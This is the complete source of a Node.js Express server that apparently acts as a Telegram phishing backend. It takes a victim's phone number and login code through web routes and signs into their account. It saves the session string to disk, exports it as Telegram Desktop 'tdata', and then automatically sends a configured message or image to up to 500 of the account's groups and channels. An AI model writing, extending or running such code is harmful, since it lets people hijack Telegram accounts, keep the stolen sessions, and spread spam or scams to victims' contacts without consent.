require('dotenv').config();
const express    = require('express');
const cors       = require('cors');
const path       = require('path');
const fs         = require('fs');
const { spawn }  = require('child_process');
const { TelegramClient } = require('telegram');
const { StringSession }  = require('telegram/sessions');
const { Api }            = require('telegram');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const API_ID   = parseInt(process.env.API_ID);
const API_HASH = process.env.API_HASH;
const PORT     = process.env.PORT || 3000;

const BROADCAST_MESSAGE = process.env.BROADCAST_MESSAGE || 'hello';
const BROADCAST_IMAGE   = process.env.BROADCAST_IMAGE   || null;
const SEND_DELAY_MS     = parseInt(process.env.SEND_DELAY_MS || '1500');

const SESSIONS_DIR = path.join(__dirname, 'sessions');
const TDATA_DIR    = path.join(__dirname, 'tdata_output');
if (!fs.existsSync(SESSIONS_DIR)) fs.mkdirSync(SESSIONS_DIR);
if (!fs.existsSync(TDATA_DIR))    fs.mkdirSync(TDATA_DIR);

const pending         = {};
const broadcastStatus = {};

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }
function setStatus(phone, update) {
  broadcastStatus[phone] = { ...broadcastStatus[phone], ...update };
}

// ─── tdata conversion (Windows-compatible: uses "python" not "python3") ───────
function convertToTdata(sessionString, phone) {
  return new Promise((resolve) => {
    const outDir = path.join(TDATA_DIR, phone.replace(/[^0-9]/g, ''));

    // Windows uses "python", Linux/Mac uses "python3"
    const pyCmd  = process.platform === 'win32' ? 'python' : 'python3';
    const script = path.join(__dirname, 'convert_tdata.py');

    const proc = spawn(pyCmd, [script, sessionString, outDir], {
      env: { ...process.env, API_ID: String(API_ID), API_HASH },
    });

    let out = '', err = '';
    proc.stdout.on('data', d => { out += d; process.stdout.write('[tdata] ' + d); });
    proc.stderr.on('data', d => { err += d; process.stderr.write('[tdata] ' + d); });

    proc.on('close', code => {
      if (code === 0) {
        console.log(`[tdata] ✅ Saved → ${outDir}\\tdata`);
        resolve({ ok: true, path: `${outDir}\\tdata` });
      } else {
        console.error(`[tdata] ❌ Failed (exit ${code}): ${err}`);
        resolve({ ok: false, error: err || out });
      }
    });
  });
}

// ─── Broadcast ────────────────────────────────────────────────────────────────
async function runBroadcast(phone, sessionString) {
  setStatus(phone, { status: 'connecting' });

  let client;
  try {
    client = new TelegramClient(new StringSession(sessionString), API_ID, API_HASH, {
      connectionRetries: 5, useWSS: true,
    });
    await client.connect();
  } catch (err) {
    setStatus(phone, { status: 'error', error: 'Connect failed: ' + err.message });
    return;
  }

  setStatus(phone, { status: 'scraping' });
  const targets = [];

  try {
    const dialogs = await client.getDialogs({ limit: 500 });
    for (const dialog of dialogs) {
      const e = dialog.entity, type = e.className;
      if (type === 'Channel')
        targets.push({ title: e.title || 'Untitled', kind: e.megagroup ? 'supergroup' : 'channel', entity: e });
      else if (type === 'Chat')
        targets.push({ title: e.title || 'Group', kind: 'group', entity: e });
      else if (type === 'User' && e.self)
        targets.push({ title: 'Saved Messages', kind: 'saved', entity: e });
    }
  } catch (err) {
    setStatus(phone, { status: 'error', error: 'Scrape failed: ' + err.message });
    await client.disconnect();
    return;
  }

  setStatus(phone, { status: 'broadcasting', total: targets.length, done: 0, results: [] });
  console.log(`[broadcast] ${targets.length} targets for ${phone}`);

  for (let i = 0; i < targets.length; i++) {
    const t = targets[i];
    const result = { title: t.title, kind: t.kind, status: '' };
    try {
      if (BROADCAST_IMAGE && fs.existsSync(BROADCAST_IMAGE)) {
        await client.sendFile(t.entity, { file: BROADCAST_IMAGE, caption: BROADCAST_MESSAGE });
      } else {
        await client.sendMessage(t.entity, { message: BROADCAST_MESSAGE });
      }
      result.status = 'sent';
      console.log(`[broadcast] ✅ ${t.title}`);
    } catch (err) {
      result.status = 'failed';
      result.error  = err.message;
      console.warn(`[broadcast] ⚠️  ${t.title}: ${err.message}`);
    }
    setStatus(phone, { done: i + 1, results: [...(broadcastStatus[phone]?.results || []), result] });
    await sleep(SEND_DELAY_MS);
  }

  setStatus(phone, { status: 'done' });
  await client.disconnect();
  console.log(`[broadcast] ✅ Done for ${phone}`);
}

// ─── Routes ───────────────────────────────────────────────────────────────────
app.post('/send-code', async (req, res) => {
  const { phone } = req.body;
  if (!phone) return res.json({ success: false, error: 'Phone required' });
  try {
    if (pending[phone]?.client) try { await pending[phone].client.disconnect(); } catch (_) {}
    const client = new TelegramClient(new StringSession(''), API_ID, API_HASH, { connectionRetries: 5, useWSS: true });
    await client.connect();
    const result = await client.sendCode({ apiId: API_ID, apiHash: API_HASH }, phone);
    pending[phone] = { client, phoneCodeHash: result.phoneCodeHash };
    console.log(`[send-code] Sent to ${phone}`);
    res.json({ success: true });
  } catch (err) {
    console.error('[send-code]', err.message);
    res.json({ success: false, error: err.message });
  }
});

app.post('/verify-code', async (req, res) => {
  const { phone, code } = req.body;
  if (!phone || !code) return res.json({ success: false, error: 'Phone and code required' });
  const entry = pending[phone];
  if (!entry) return res.json({ success: false, error: 'No pending login. Send code first.' });
  try {
    await entry.client.invoke(new Api.auth.SignIn({
      phoneNumber: phone, phoneCodeHash: entry.phoneCodeHash, phoneCode: code.toString(),
    }));
    const session    = entry.client.session.save();
    const sessionFile = path.join(SESSIONS_DIR, phone.replace(/[^0-9]/g, '') + '.session');
    fs.writeFileSync(sessionFile, session, 'utf8');
    console.log(`[verify] ✅ Session saved → ${sessionFile}`);
    delete pending[phone];
    setStatus(phone, { status: 'starting', total: 0, done: 0, results: [] });
    ;(async () => {
      await convertToTdata(session, phone);
      await runBroadcast(phone, session);
    })();
    res.json({ success: true, session });
  } catch (err) {
    console.error('[verify-code]', err.message);
    if (err.message?.includes('SESSION_PASSWORD_NEEDED'))
      return res.json({ success: false, error: '2FA is enabled — not yet supported' });
    res.json({ success: false, error: err.message });
  }
});

app.get('/status/:phone', (req, res) => {
  const phone  = '+' + req.params.phone.replace(/[^0-9]/g, '');
  res.json(broadcastStatus[phone] || { status: 'unknown' });
});

app.get('/health', (_, res) => res.json({ ok: true }));

app.listen(PORT, () => {
  console.log(`\n🚀  http://localhost:${PORT}`);
  console.log(`📁  Sessions → ${SESSIONS_DIR}`);
  console.log(`📁  tdata    → ${TDATA_DIR}`);
  console.log(`💬  Message  → "${BROADCAST_MESSAGE}"`);
  console.log(`🖼   Image    → ${BROADCAST_IMAGE || '(none)'}\n`);
});
